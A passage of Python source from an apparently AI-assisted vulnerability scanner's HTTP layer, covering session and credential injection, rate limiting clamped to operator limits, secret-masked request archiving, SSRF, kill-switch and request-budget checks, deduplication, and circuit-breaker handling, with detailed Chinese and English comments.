            logger.warning(f"⚠️ Cookie 条目格式异常（应为对象）: {domain}，已跳过")
            continue
        url_obj = URL(f"http://{domain}")
        for key, value in cookies.items():
            session.cookie_jar.update_cookies({key: value}, response_url=url_obj)
            if key.lower() == "authorization" and isinstance(value, str) and value.strip():
                candidate = value.strip()
                if not candidate.startswith(("Bearer ", "Basic ")):
                    candidate = f"Bearer {candidate}"
                auth_candidates[domain] = candidate
        injected_count += 1

    logger.info(f"✅ 已注入 {injected_count} 个域的凭证")

    if auth_candidates:
        chosen = None
        if host in auth_candidates:
            chosen = auth_candidates[host]
        else:
            for d, val in auth_candidates.items():
                if d == host or d.endswith("." + host) or host.endswith("." + d):
                    chosen = val
                    break
        if chosen is None:
            chosen = next(iter(auth_candidates.values()))
        try:
            session._default_headers["Authorization"] = chosen
            logger.info("✅ 已将 Authorization 提升为请求头（Bearer 认证生效）")
        except Exception as e:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
            logger.debug(f"设置 Authorization 头失败: {e}")


async def close_shared_session():
    """关闭共享会话。**有活跃租约时不关闭**（否则会关掉别人正在用的会话）。"""
    global _SHARED_SESSION, _PENDING_CLOSE_SESSIONS
    async with _SHARED_SESSION_LOCK:
        session, _SHARED_SESSION = _SHARED_SESSION, None
        pending, _PENDING_CLOSE_SESSIONS = list(_PENDING_CLOSE_SESSIONS), []
        if _SHARED_SESSION_LEASES > 0:
            if session is not None and not session.closed:
                _PENDING_CLOSE_SESSIONS.append(session)
            return
        for s in [session, *pending]:
            if s is None or s.closed:
                continue
            try:
                await s.close()
            except Exception:  # noqa: BLE001 - session close failures must never propagate (teardown path)
                audit_suppressed()


# ============================================================
# ============================================================
# cleared after closing) and silent (a single close failure never propagates or affects the report).
_REGISTERED_SESSIONS: "weakref.WeakSet[aiohttp.ClientSession]" = weakref.WeakSet()


def register_session(session) -> bool:
    """登记一个自建 aiohttp 会话，供收尾统一关闭。

    幂等、静默：重复登记 / 不可弱引用 / 传入 None 都只是无事发生。
    返回是否登记成功（调用方无需关心，仅便于测试与排障）。
    """
    try:
        if session is None:
            return False
        _REGISTERED_SESSIONS.add(session)
        return True
    except TypeError:
        return False
    except Exception:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
        audit_suppressed()
        return False


async def close_all_registered_sessions() -> int:
    """关闭登记簿里所有"尚未关闭"的自建会话，返回实际关闭数。

    语义保证（供 scan_runner 收尾调用）：
      · **幂等**：已关闭的跳过；无论成败都清空登记簿（下次扫描重新登记）；
      · **静默**：单个会话 close() 抛异常只吞掉并继续，本函数永不外抛；
      · 弱引用已失效（对象被 GC）的条目自然消失，不影响计数。
    """
    try:
        pending = list(_REGISTERED_SESSIONS)
    except Exception:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
        return 0
    closed = 0
    for sess in pending:
        try:
            if sess is None or getattr(sess, "closed", True):
                continue
            await sess.close()
            closed += 1
        except Exception:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
            audit_suppressed()
    try:
        _REGISTERED_SESSIONS.clear()
    except Exception:  # noqa: BLE001
        audit_suppressed()
    if closed:
        logger.debug(f"🔒 已关闭 {closed} 个扫描期自建 aiohttp 会话")
    return closed


# ============================================================
# ============================================================
class _RateLimiter:
    """代理：统一使用 ai.orchestration.rate_limiter.AdaptiveRateLimiter 作为唯一实现。
    为避免 core/utils ↔ ai.orchestration.rate_limiter ↔ core.settings 的循环导入，
    将 impl 初始化放在首次 acquire() 时懒加载。"""

    HTTP_BUCKET = "http_target"

    def __init__(self, rate: float):
        self._rate = float(rate or 0.0)
        self._impl = None
        self._init_lock = None  # don't create the asyncio.Lock at module import either? Keep None
        self._http_stats = {"acquire": 0, "wait_s": 0.0, "success": 0, "failure": 0}

    async def _ensure_impl(self):
        if self._impl is not None:
            return
        if self._init_lock is None:
            self._init_lock = asyncio.Lock()
        async with self._init_lock:
            if self._impl is not None:
                return
            from vulnclaw.ai.orchestration.rate_limiter import AdaptiveRateLimiter
            self._impl = AdaptiveRateLimiter(max(int(self._rate), 1))

    @property
    def rate(self) -> float:
        """当前生效 QPS。2026-10-22 起为 property：setter 会同步到 impl 内部 _model_qps。

        历史缺陷：_global_rate_limit.rate = new_qps 只改代理属性，AdaptiveRateLimiter
        内部 _model_qps['http_target'] 仍是旧值 ⇒ 429 降速/容量探测结果对真实发包
        毫无影响（core/utils.py 曾有两处 :1919/:1951 直改 .rate）。
        """
        return float(getattr(self, "_rate", 0.0) or 0.0)

    @rate.setter
    def rate(self, qps):
        try:
            self._rate = float(qps or 0.0)
        except Exception:  # noqa: BLE001
            return
        _impl = self._impl
        if _impl is None:
            return
        try:
            _loop = asyncio.get_running_loop()
        except RuntimeError:  # noqa: BLE001 - Only log when no event loop, apply on next acquire
            return
        _loop.create_task(_impl.set_qps(self._rate, self.HTTP_BUCKET))

    async def acquire(self, tokens: int = 1):
        await self._ensure_impl()
        _stats = self._http_stats
        _stats["acquire"] += max(1, int(tokens))
        _waited = 0.0
        for _ in range(max(1, int(tokens))):
            _waited += float(await self._impl.acquire(self.HTTP_BUCKET) or 0.0)
        _stats["wait_s"] += _waited
        return _waited

    async def set_qps(self, qps: float):
        """运行时动态调整全局 HTTP 限流 QPS（目标容量探测结果应用）。"""
        self._rate = float(qps or 0.0)
        await self._ensure_impl()
        await self._impl.set_qps(qps, self.HTTP_BUCKET)


_global_rate_limit = _RateLimiter(settings.rps)


def clamp_qps_to_rps(qps: float) -> float:
    """外部来源（容量探测等）的 QPS 建议必须钳制在操作者配置口径内。

    背景（2026-09-24）：容量探测 safe_qps 封顶 target_probe_qps_cap（默认 50），
    不感知 RPS 配置；曾把 RPS=3 的会话抬到 ~5.6 QPS——突破 HackerOne 政策口径。
    只降不升（orchestrator 的 _probed_qps 分支本就如此），下限由 set_qps 的
    _min_qps 保证。异常时原样返回（不因钳制失败阻塞应用）。
    """
    try:
        return round(min(float(qps), max(float(settings.rps), 0.5)), 2)
    except Exception:  # noqa: BLE001 - clamping failure must never affect the caller
        try:
            return float(qps)
        except Exception:  # noqa: BLE001
            return 0.0



# ============================================================
# ============================================================
# 3xx external redirect / request failure (no response) / engine explicitly calls mark_http_archive_candidate();
_ARCHIVE_DIRNAME = "http_archive"
_ARCHIVE_MAX_BYTES = 64 * 1024 * 1024
_ARCHIVE_SENSITIVE_HEADERS = frozenset({
    "cookie", "set-cookie", "authorization", "x-auth-token", "x-api-key",
    "proxy-authorization",
})
_ARCHIVE_SELF_FILE = os.path.abspath(__file__)
_ARCHIVE_STDLIB_DIR = os.path.dirname(os.path.abspath(os.__file__))
_ARCHIVE_CANDIDATE_MARK: "contextvars.ContextVar[Optional[str]]" = contextvars.ContextVar(
    "vulnclaw_http_archive_candidate", default=None
)
_ARCHIVE_PATH: Optional[str] = None


def mark_http_archive_candidate(reason: str) -> None:
    """把**紧随其后的那个 HTTP 请求**标记为归档候选（仅在 HTTP_ARCHIVE 开启时有意义）。

    用法（引擎侧，无需改动本模块）：在"疑似命中/需要人工复核"的请求前调用一次即可；
    标记是一次性的，被下一个归档判定消费。任何失败都静默——它绝不能影响扫描。

    ⛔⛔ **未接线（2026-10-07 核实，T4-2 决策）** —— 本函数在 `src/` 下**零调用**。

    证据（AST 的 `Call` 节点遍历，不是文本查找——`config/settings.py` 的字段注释里
    写了本函数名，用文本查会得到假阳性"已接线"）：`src/**/*.py` 命中数 = 0。

    后果：归档判定的 5 条候选来源里，「引擎显式标记」这一条**恒为 False**。
    也就是说**一条"返回 200 但疑似命中"的请求（正是本函数的设计目标）不会被归档**
    —— 而 `settings.py` 里开归档的目的正是"排查为什么这个 payload 没报/报了"，
    最需要留痕的那一类恰好留不下。

    同类"声明≠接线"取证：全仓"需人工复核/candidate_reason"命中的都是 finding 的
    description/evidence 文本（如 `engines/web_xss_engines.py:604`），**不触发任何归档标记**。

    若将来要接线：`tests/test_t4_archive_mark_leak.py::TestProductionWiringStatus`
    会转红（属预期），届时请同步更新本段与 T4-2 决策文档
    `docs/records/incidents/2026-10-07-t4-2-archive-candidate-unwired.md`。

    ⚠️ 开关关闭时**不留标记**（2026-10-07 修）。原因：标记的唯一消费点在
    `_archive_http_exchange`，而该函数**第一条语句**就是 `if not settings.http_archive:
    return` —— 开关关着时消费点根本到不了，标记会滞留在 ContextVar 里。
    而 `ContextVar.set()` 写的是**当前上下文**：`asyncio.run` 的 Task 只继承一份
    **副本**，Task 内的 `set(None)` 清不掉外层留下的那份。于是标记会跨请求/跨测试
    泄漏，等开关被后续代码打开时，"本该跳过的干净 200"会被上一个请求的残留理由
    强制拉进归档（实测：干净 200 被记成 candidate=True，reason=上一次的理由）。
    这就是"单跑全绿、合跑红"与"期望 1 实际 3"的一个确定机制。
    """
    try:
        if not settings.http_archive:
            return
        _ARCHIVE_CANDIDATE_MARK.set(str(reason or "marked")[:120])
    except Exception:  # noqa: BLE001 Mark failure must not affect the main process
        audit_suppressed()


def _archive_file_path() -> str:
    """本进程归档文件路径（懒创建；名=时间戳_pid_随机）。"""
    global _ARCHIVE_PATH
    if _ARCHIVE_PATH is None:
        d = Path(PROJECT_CACHE_DIR) / _ARCHIVE_DIRNAME
        d.mkdir(parents=True, exist_ok=True)
        _ARCHIVE_PATH = str(
            d / f"{time.strftime('%Y%m%d_%H%M%S')}_{os.getpid()}_{os.urandom(3).hex()}.jsonl"
        )
    return _ARCHIVE_PATH


def _reset_http_archive_state() -> None:
    """重置归档进程内状态（文件路径 + 候选标记）；供测试与长驻进程复用。"""
    global _ARCHIVE_PATH
    _ARCHIVE_PATH = None
    try:
        _ARCHIVE_CANDIDATE_MARK.set(None)
    except Exception:  # noqa: BLE001
        audit_suppressed()


def _archive_open_append(path: str):
    """以行缓冲追加方式打开归档文件（单独抽出：便于测试模拟"打开文件失败"）。"""
    return open(path, "a", encoding="utf-8", newline="\n")


def _archive_mask_secret(name: str, value) -> Dict:
    """敏感值 → {name,len,sha256_8}，**绝不落原值**。"""
    raw = value if isinstance(value, str) else ("" if value is None else str(value))
    return {
        "name": name,
        "len": len(raw),
        "sha256_8": hashlib.sha256(raw.encode("utf-8", "replace")).hexdigest()[:8],
    }


def _archive_sanitize_headers(headers, raw_secrets: bool) -> Dict:
    """头字典 → 可落盘形态；敏感头（除非 raw_secrets）只留长度与哈希。"""
    out: Dict = {}
    for k, v in (headers or {}).items():
        name = str(k)
        if not raw_secrets and name.lower() in _ARCHIVE_SENSITIVE_HEADERS:
            out[name] = _archive_mask_secret(name, v)
        else:
            out[name] = v if isinstance(v, str) else str(v)
    return out


def _archive_truncate(text, limit: int) -> Tuple[str, bool]:
    """截断到 limit 个字符，返回 (文本, 是否截断)。"""
    if not isinstance(text, str):
        text = "" if text is None else str(text)
    if limit <= 0 or len(text) <= limit:
        return text, False
    return text[:limit], True


def _archive_body_text(body) -> str:
    """请求体 → 文本（bytes 按 utf-8 尽力解码；dict/list 走 JSON）。"""
    if body is None:
        return ""
    if isinstance(body, str):
        return body
    if isinstance(body, (bytes, bytearray)):
        return bytes(body).decode("utf-8", "replace")
    try:
        return json.dumps(body, ensure_ascii=False, default=str)
    except Exception:  # noqa: BLE001
        return str(body)


def _archive_is_external_redirect(url: str, headers) -> bool:
    """3xx 且 Location 指向外部域（跨站跳转常是被忽略的检测/利用信号）。"""
    loc = ""
    for k, v in (headers or {}).items():
        if str(k).lower() == "location":
            loc = str(v)
            break
    if not loc:
        return False
    try:
        dst = (urllib.parse.urlparse(loc).hostname or "").lower()
        src = (urllib.parse.urlparse(url).hostname or "").lower()
    except Exception:  # noqa: BLE001
        return False
    if not dst or not src:
        return False
    return dst != src and not dst.endswith("." + src)


def _archive_frame_label(frame) -> Optional[str]:
    """栈帧 → "file:line"；本模块或标准库/框架帧返回 None（不是业务调用方）。"""
    try:
        fname = os.path.abspath(frame.f_code.co_filename)
    except Exception:  # noqa: BLE001
        return None
    if fname == _ARCHIVE_SELF_FILE or fname.startswith(_ARCHIVE_STDLIB_DIR + os.sep):
        return None
    return f"{os.path.basename(fname)}:{frame.f_lineno}"


def _archive_caller() -> str:
    """调用方 "file:line"（最近的**业务**栈帧；只在真正归档时计算）。

    两条路径，缺一不可：
      ① 异步：被事件循环恢复的协程帧，其 `f_back` 指向 asyncio 内部（实测恒为
         `events.py:NN`，零信息量），真实调用关系只在 Task 的 **await 链**里 ——
         故用 `Task.get_stack()` 取 `_http_request` 帧之前最近的业务帧；
      ② 同步（sync_get/sync_post）：直接按 `f_back` 上溯即可。
    本模块自身与标准库/第三方库（asyncio/aiohttp/…）的帧一律跳过。
    """
    try:
        task = None
        try:
            task = asyncio.current_task()
        except RuntimeError:
            task = None
        if task is not None:
            frames = task.get_stack(limit=None) or []
            idx = -1
            for i, fr in enumerate(frames):
                if (fr.f_code.co_name == "_http_request"
                        and os.path.abspath(fr.f_code.co_filename) == _ARCHIVE_SELF_FILE):
                    idx = i
                    break
            if idx > 0:
                for fr in reversed(frames[:idx]):
                    label = _archive_frame_label(fr)
                    if label:
                        return label
        frame = sys._getframe(1)
        while frame is not None:
            label = _archive_frame_label(frame)
            if label:
                return label
            frame = frame.f_back
    except Exception:  # noqa: BLE001
        audit_suppressed()
    return ""


def _archive_write_line(line: str) -> None:
    """追加一行 JSONL；文件超 64MB 先滚动为 *.jsonl.1（用 os.replace，不删文件）。"""
    path = _archive_file_path()
    try:
        if os.path.exists(path) and os.path.getsize(path) >= _ARCHIVE_MAX_BYTES:
            os.replace(path, path + ".1")
    except OSError:
        audit_suppressed()
    with _archive_open_append(path) as f:
        f.write(line)


def _archive_http_exchange(
    method: str,
    url: str,
    req_headers: Optional[Dict] = None,
    req_body=None,
    result: Optional[Tuple[int, str, Dict]] = None,
    elapsed_ms: float = 0.0,
    error: str = "",
    candidate: Optional[bool] = None,
) -> None:
    """归档一次 HTTP 交换（候选过滤 + 脱敏 + 截断 + 全异常静默）。

    热路径约定：**第一条语句**就是开关判定，关闭时立即返回（不做任何字符串
    处理/栈回溯/JSON 构造）。返回 None，永不抛异常。
    """
    if not settings.http_archive:
        return
    try:
        full = bool(settings.http_archive_full)
        status, text, resp_headers = result if result else (0, "", {})

        marked = _ARCHIVE_CANDIDATE_MARK.get()
        if marked is not None:
            _ARCHIVE_CANDIDATE_MARK.set(None)

        if candidate is None:
            candidate = bool(
                marked
                or error                     # Request failed (timeout/disconnect/network error)
                or status == 0
                or status >= 400
                or (300 <= status < 400 and _archive_is_external_redirect(url, resp_headers))
            )
        if not full and not candidate:
            return

        body_limit = max(0, int(settings.http_archive_max_body_kb or 0)) * 1024
        raw_secrets = bool(settings.http_archive_raw_secrets)
        req_body_text, req_trunc = _archive_truncate(_archive_body_text(req_body), body_limit)
        resp_body_text, resp_trunc = _archive_truncate(text, body_limit)

        record = {
            "ts": round(time.time(), 3),
            "method": method,
            "url": url,
            "status": status,
            "elapsed_ms": round(elapsed_ms, 1),
            "candidate": bool(candidate),
            "candidate_reason": marked or (error[:200] if error else ""),
            "req_headers": _archive_sanitize_headers(req_headers, raw_secrets),
            "req_body": req_body_text,
            "req_body_truncated": req_trunc,
            "resp_headers": _archive_sanitize_headers(resp_headers, raw_secrets),
            "resp_body": resp_body_text,
            "resp_body_truncated": resp_trunc,
            "caller": _archive_caller(),
        }
        _archive_write_line(json.dumps(record, ensure_ascii=False, default=str) + "\n")
    except Exception:  # noqa: BLE001 - Archive failure must not affect the main process or request itself
        audit_suppressed()


# ============================================================
# ============================================================
# Optimization 2: Time-out categorization - static resources should give up after 5s no response; API class 20s; others follow global settings
_STATIC_TIMEOUT_EXTS = (
    '.css', '.js', '.png', '.jpg', '.jpeg', '.gif', '.svg', '.ico', '.bmp',
    '.woff', '.woff2', '.ttf', '.eot', '.otf', '.map', '.webp', '.avif',
    '.mp4', '.webm', '.mp3', '.ogg', '.wav',
)
_API_PATH_KEYWORDS = ('/api/', '/graphql', '/rest/', '/v1/', '/v2/', '/v3/')


def _timeout_for_url(url: str, default: int) -> int:
    """按 URL 类型分档超时（静态 5s / API 20s / 其他 default）。"""
    try:
        path = urllib.parse.urlparse(url or "").path.lower()
    except Exception:  # noqa: BLE001
        return default
    if any(path.endswith(ext) for ext in _STATIC_TIMEOUT_EXTS):
        return min(5, default)
    if any(kw in path for kw in _API_PATH_KEYWORDS):
        return min(20, default)
    return default


_UNSET = object()


def _egress_ssrf_block_reason(url: str) -> Optional[str]:
    """工作流8：出站白名单 + 平台级 SSRF/DNS-rebinding 统一检查（同步）。

    供 aiohttp 主链路（_http_request）与 requests 兼容链路（sync_get/sync_post）复用，
    与 httpx 路径（http_client._http2_request）同源 —— 默认
    （EGRESS_ALLOWLIST 为空 且 SSRF_GUARD != "1"）零 import、零开销返回 None，
    行为与旧版完全一致；命中返回拦截原因字符串，调用方据此返回 (0, 原因, {})。
    """
    if not (settings.egress_allowlist or str(settings.ssrf_guard or "").strip()):
        return None
    from vulnclaw.core.http_client import (
        check_egress, check_ssrf, EgressBlockError, SSRFGuardError,
    )
    try:
        check_egress(url)
        check_ssrf(url)
    except (EgressBlockError, SSRFGuardError) as exc:
        logger.warning(f"🛡️ 出站安全防护拦截请求 {url}: {exc}")
        return str(exc)
    return None


def _kill_switch_block_reason(url: str) -> Optional[str]:
    """执行控制平面第一道闸：操作员全局急停（供三条出站路径复用，同步）。

    判定、TTL 缓存与"先落台账再抛"**全部委托** `core/http_client.py::check_kill_switch`
    —— 全平台只有这一份实现（本仓纪律：绝不新建第二套判定/缓存/落账）。本函数只做
    "异常 → 返回值" 的形态适配，与 `_egress_ssrf_block_reason` 同款：命中返回拦截
    原因字符串，调用方据此返回 `(0, 原因, {})`（与超时/网络错误同一约定，不抛异常
    中断主流程）。

    默认（`settings.kill_switch_file` 为空串）= 不启用 ⇒ **零 import、零 stat** 返回
    None，与改动前逐字节一致。惰性 import 理由：`http_client` 只在函数体内
    （`check_request_budget` :425）反向 import 本模块，模块级不成环；此处仍走函数内
    import，一是与本文件既有约定一致（:1132 / :2196），二是默认配置下连
    `http_client`（及其可选依赖 httpx）都不加载。
    """
    if not str(settings.kill_switch_file or "").strip():
        return None
    from vulnclaw.core.http_client import KillSwitchError, check_kill_switch
    try:
        check_kill_switch(url)
    except KillSwitchError as exc:
        return str(exc)
    return None


def _request_budget_block_reason(url: str) -> Optional[str]:
    """执行控制平面第二道闸：单目标请求预算（供**自己发请求**的出口复用，同步）。

    与 aiohttp 主链路 / httpx 收口**共用同一计数器**：直接复用
    `core/http_client.py::check_request_budget`，后者内部走本模块既有的
    `effective_http_budget` / `http_budget_exhausted` / `_count_http_request`
    （`_HTTP_REQ_COUNT`），不新建第二套预算状态。

    默认（`http_max_requests_per_target <= 0`）= 不限 ⇒ `check_request_budget`
    首行即返回，**连计数都不做** ⇒ 默认配置下调用本函数零行为变化。
    """
    if int(settings.http_max_requests_per_target or 0) <= 0:
        return None
    from vulnclaw.core.http_client import BudgetExceededError, check_request_budget
    try:
        check_request_budget(url)
    except BudgetExceededError as exc:
        return str(exc)
    return None


# ============================================================
# ============================================================
_LAST_REQUEST_TS: float = 0.0


def seconds_since_last_request() -> float:
    """距最近一次**真实发出**的 HTTP 请求过了多少秒。

    用途：进度心跳（`scan_main._run_scan_with_exit_cleanup`）。收尾阶段（AI 分析 /
    PoC 生成 / 报告渲染）按设计不发目标请求 —— 这个数字把"正常收尾"与"真卡死"分开。
    见 docs/records/incidents/2026-09-20-heartbeat-and-buffered-log-hang.md —— 实测：10 分钟
    无请求 + 日志被 MemoryHandler 缓冲 ⇒ 用户以为扫描卡死。
    """
    t0 = _LAST_REQUEST_TS
    if not t0:
        return float("inf")
    return max(0.0, time.time() - t0)


def active_proxy() -> Optional[str]:
    """当前生效的代理（``settings.proxy`` 优先，其次代理池）。

    **自建会话**的调用方（裸 ``aiohttp.ClientSession()``）必须显式把它传进每次请求。
    见 docs/records/incidents/2026-09-20-bare-session-bypass-burp.md —— 真扫实证：裸会话
    不带代理 ⇒ 那部分流量绕过平台代理（归档里出现直连公网 IP 的请求），既不在代理链路里
    留下可见记录，也拿不到代理侧的重试/容错与可视化。
    """
    try:
        return settings.proxy or _pool_active_proxy() or None
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single point exception must not interrupt the main process
        return None


_PROTO_PARSE_MARKERS = (
    "bad status line", "expected dot", "http/2 ", "invalid http version", "expected hh",
)


def _is_protocol_parse_error(err: BaseException) -> bool:
    """是否为"起始行不可解析"类协议错误（换一条新连接可解）。"""
    text = f"{type(err).__name__} {err}".lower()
    return any(m in text for m in _PROTO_PARSE_MARKERS)


_SELF_INFLICTED_MARKERS = (
    "session is closed",
    "connector is closed",
    "client session is closed",
    "cannot connect to host none",
)


def _is_self_inflicted_error(err: BaseException) -> bool:
    """是否为**扫描器自己**造成的失败（会话/连接被我们自己关掉），而非目标不合作。

    2026-11-04 真实靶场跑批事故（三个靶场独立复现）：租约归零 ⇒ 共享会话被
    `_close_if_unleased` 关掉 ⇒ 调用方仍拿旧引用发请求 ⇒ `Session is closed`
    ⇒ 旧的 `except Exception: note_target_fail(url)` 把**自己的错误**计成目标失败
    ⇒ 0.5s 内连发 27 条 ⇒ 打到阈值 25 ⇒ 熔断 60s ⇒
    `phases_executor` 判 `evidence_starved:breaker` 直接 `return None`
    ⇒ sqli/xss/cmdi/weak_credential/idor 全部 `ran=0 skipped=2`。

    判据只认**明确指向本进程会话状态**的错误文本，不做宽泛匹配：
    误把目标的 5xx/连接重置当成自我错误，会让真·目标故障不再熔断（反向失效）。
    """
    text = f"{type(err).__name__} {err}".lower()
    return any(m in text for m in _SELF_INFLICTED_MARKERS)


def mark_network_activity() -> None:
    """把"平台发起了一次对目标的网络活动"记到心跳时间戳上。

    **覆盖外部工具**（katana / httpx / nuclei / ffuf …）：它们不走 ``_http_request``，
    但同样是对目标的真实请求。
    见 docs/records/incidents/2026-09-20-bare-session-bypass-burp.md —— 不记的话心跳会显示
    "尚未发出请求"，把"工具正在跑"误报成"没有请求"（真扫实证：代理侧历史里近 1 小时
    2131 条流量，而心跳写着"尚未发出请求"——只统计了平台自己的 aiohttp 客户端）。
    """
    global _LAST_REQUEST_TS
    _LAST_REQUEST_TS = time.time()


# ============================================================
# ============================================================
# Background (real qualitative): In one round of ******* scan, 216 exceptions in HTTP archive - 70% are 429, 121 are request failures
# While global QPS is still 3 ⇒ ①Task timeout 240s (13); ②Queue backlog (109 still running at end)
_TARGET_429: Dict[str, float] = {"last_ts": 0.0, "hits": 0.0, "last_ok_ts": 0.0, "ceiling": 0.0}

# ============================================================
# Request deduplication + target failure circuit break (driven by empirical evidence on 2026-09-27)
# ============================================================
# Background (measured): In one round of ******* scan, 3808 (67.8%) of 5616 archive requests are unresponsive or failed
# Therefore, add two gates: ①Same request only once in a short period; ②Host failure threshold triggers circuit break cooling
#
_DEDUP_SEEN: Dict[str, float] = {}
_DEDUP_MAX = 20000
_TARGET_FAIL: Dict[str, Dict[str, Any]] = {}

# 2026-12-23 R17c：断路器分型状态机（closed → open → half_open → closed）。
# 只有 transport 失败（status 0 / DNS / 连接重置）才计入熔断；5xx 是「服务端可达但报错」
# 的 server_error 信号，连续 10 次只把 QPS 减半，绝不打开断路器；429 走既有 note_target_429；
# 403/WAF 交给 WAF 哨兵。
_BREAKER_KINDS = ("transport", "server_error", "rate_limited", "blocked")
_BREAKER_COOLDOWN_MAX_S = 300.0
_BREAKER_HALVE_AFTER_SERVER_ERRORS = 10
_BREAKER_PROBE_TTL_S = 30.0

#
# Contract (only change return value, **do not change whether it goes out of the network**):
# ⑥ Reuse TTL settings.http_dedup_ttl_s (same as deduplication window, no second set of TTL)
_DEDUP_RESP: Dict[str, tuple] = {}          # key -> (ts, status, text, headers)
_DEDUP_RESP_MAX = 512
_DEDUP_RESP_MAX_CHARS = 262144
_DEDUP_RESP_CHAR_BUDGET = 32 * 1024 * 1024
_DEDUP_RESP_CHARS = 0


def _dedup_eligible(method: str, url: str, body) -> bool:
    """是否属于「参与去重/回放」的请求形态（与 http_dedup_should_skip 的白名单同源）。

    只有「无 query 且无 body 的 GET」参与 —— 带 query / 带 body 的是参数化证据请求，
    其定义就是重复观测同一 URL 做 baseline/payload 对照，绝不能被回放顶替。
    """
    try:
        if str(method).upper() != "GET":
            return False
        if body:
            return False
        if urllib.parse.urlsplit(str(url)).query:
            return False
        return True
    except Exception:  # noqa: BLE001
        return False


def _dedup_resp_record(method: str, url: str, body, headers, resp) -> None:
    """请求真实拿到响应后登记「可回放副本」。不合规一律不记（宁缺勿造）。"""
    if not settings.http_dedup_enabled:
        return
    if not _dedup_eligible(method, url, body):
        return
    try:
        if not resp or len(resp) < 2:
            return
        status, text = resp[0], resp[1]
        hdrs = resp[2] if len(resp) > 2 else {}
        # ④ Sentry/failure must not enter the table (otherwise "replay a failure" is equivalent to forging evidence)
        if status is None:
            return
        try:
            if int(status) <= 0:
                return
        except (TypeError, ValueError):
            return
        body_s = str(text if text is not None else "")
        if len(body_s) > _DEDUP_RESP_MAX_CHARS:
            return
        key = _req_dedup_key(method, url, body, headers)
        global _DEDUP_RESP_CHARS
        prev = _DEDUP_RESP.get(key)
        if prev is not None:
            _DEDUP_RESP_CHARS -= len(prev[2] or "")
        need = len(body_s)
        if _DEDUP_RESP_CHARS + need > _DEDUP_RESP_CHAR_BUDGET:
            _DEDUP_RESP.pop(key, None)
            return
        _DEDUP_RESP[key] = (time.time(), status, body_s, _CIHeaders(hdrs or {}))
        _DEDUP_RESP_CHARS += need
        while len(_DEDUP_RESP) > _DEDUP_RESP_MAX:
            oldest = min(_DEDUP_RESP, key=lambda k: _DEDUP_RESP[k][0])
            _DEDUP_RESP_CHARS -= len(_DEDUP_RESP[oldest][2] or "")
            _DEDUP_RESP.pop(oldest, None)
    except Exception:  # noqa: BLE001 - Logging failure must not block the main request process
        return


def _dedup_replay(method: str, url: str, body=None, headers=None):
    """去重命中时取回放副本；无/过期/失效 ⇒ None（调用方退回原哨兵语义）。

    TTL 取自 settings.http_dedup_ttl_s —— 与去重窗口**同一口径**，
    否则会出现「去重已放行但回放仍在用旧数据」的第二套时间语义。
    """
    if not settings.http_dedup_enabled:
        return None
    if not _dedup_eligible(method, url, body):
        return None
    try:
        key = _req_dedup_key(method, url, body, headers)
        rec = _DEDUP_RESP.get(key)
        if not rec:
            return None
        ts, status, text, hdrs = rec
        ttl = float(settings.http_dedup_ttl_s or 600)
        if time.time() - float(ts) >= ttl:
            return None
        from vulnclaw.engines.base import is_transport_sentinel
        if is_transport_sentinel(status, text):
            return None
        return int(status), str(text), _CIHeaders(hdrs or {})
    except Exception:  # noqa: BLE001
        return None


def _req_dedup_key(method: str, url: str, body, headers) -> str:
    """去重键：方法 + URL + body + Cookie（含身份，避免误吞换身份的对比请求）。"""
    import hashlib
    cookie = ""
    for k, v in (headers or {}).items():
        if str(k).lower() == "cookie":
            cookie = str(v)
            break
    raw = "%s|%s|%s|%s" % (str(method).upper(), str(url), body or "", cookie)
    return hashlib.sha1(raw.encode("utf-8", "replace")).hexdigest()


def http_dedup_should_skip(method: str, url: str, body=None, headers=None) -> bool:
    """相同请求（同方法/URL/body/Cookie）在 TTL 内已发过 ⇒ True（应跳过）。"""
    if not settings.http_dedup_enabled:
        return False
    # status=0 Sentry sequence ⇒ check() returns None at L0 access control (measured 14+ lines duration=0.0)
    try:
        if str(method).upper() != 'GET':
            return False
        _q = urllib.parse.urlsplit(str(url)).query
        if _q or body:
            return False
    except Exception:  # noqa: BLE001
        return False
    try:
        key = _req_dedup_key(method, url, body, headers)
        now = time.time()
        ttl = float(settings.http_dedup_ttl_s or 600)
        if key in _DEDUP_SEEN and now - _DEDUP_SEEN[key] < ttl:
            return True
        # 2026-10-18：Read-only. Original was 'read+write' together — failed requests were logged too.
        # Engine can't get real response ⇒ check() returns None at L0 gate 0.0s.
        # Logging is now done by _dedup_mark after real response, failed requests are not logged ⇒ retry next time.
    except Exception:  # noqa: BLE001
        return False
    return False


def _dedup_mark(method: str, url: str, body=None, headers=None) -> None:
    """请求真实发出并拿到响应后才登记去重（2026-10-18）。

    与 http_dedup_should_skip 拆成 check / mark 两步：
      - should_skip 只读表，绝不写表；
      - 只有走到真实发请求且拿到 _result 的路径才 mark。
    失败（超时/拒连/协议错/重试耗尽）不 mark ⇒ 下一轮同请求会真发，
    彻底消除「一次抖动废掉整个 TTL」与「证据请求被哨兵替换」两类缺陷。
    去重收益仍在：第 3 次及以后的重复请求照样被跳过。
    """
    if not settings.http_dedup_enabled:
        return
    try:
        key = _req_dedup_key(method, url, body, headers)
        _DEDUP_SEEN[key] = time.time()
        if len(_DEDUP_SEEN) > _DEDUP_MAX:
            for k in sorted(_DEDUP_SEEN, key=_DEDUP_SEEN.get)[:_DEDUP_MAX // 2]:
                _DEDUP_SEEN.pop(k, None)
    except Exception:  # noqa: BLE001
        return


def _is_loopback_host(host: str) -> bool:
    """本机回环目标判定（失败熔断豁免用，2026-10-17）。

    靶场/本地服务不存在"目标挂掉"语义，对它熔断只会制造假阴性。
    """
    h = str(host or "").strip().lower()
    if not h:
        return False
    return (h.startswith("127.") or h == "::1" or h == "localhost"
            or h.startswith("localhost:") or h == "[::1]")


def _target_host(url: str) -> str:
    try:
        return (urllib.parse.urlparse(str(url)).hostname or "").lower()
    except Exception:  # noqa: BLE001
        return ""


def _http_breaker_exempt_loopback() -> bool:
    """测试开关：HTTP_BREAKER_EXEMPT_LOOPBACK=0 关闭回环豁免（默认保持豁免）。

    默认不设该环境变量 ⇒ 行为与 2026-10-17 起的回环豁免完全一致；置 0/false/no/off
    后回环 host 也走真实断路器语义（便于本地 mock 复现「目标失联/5xx 风暴」）。
    """
    try:
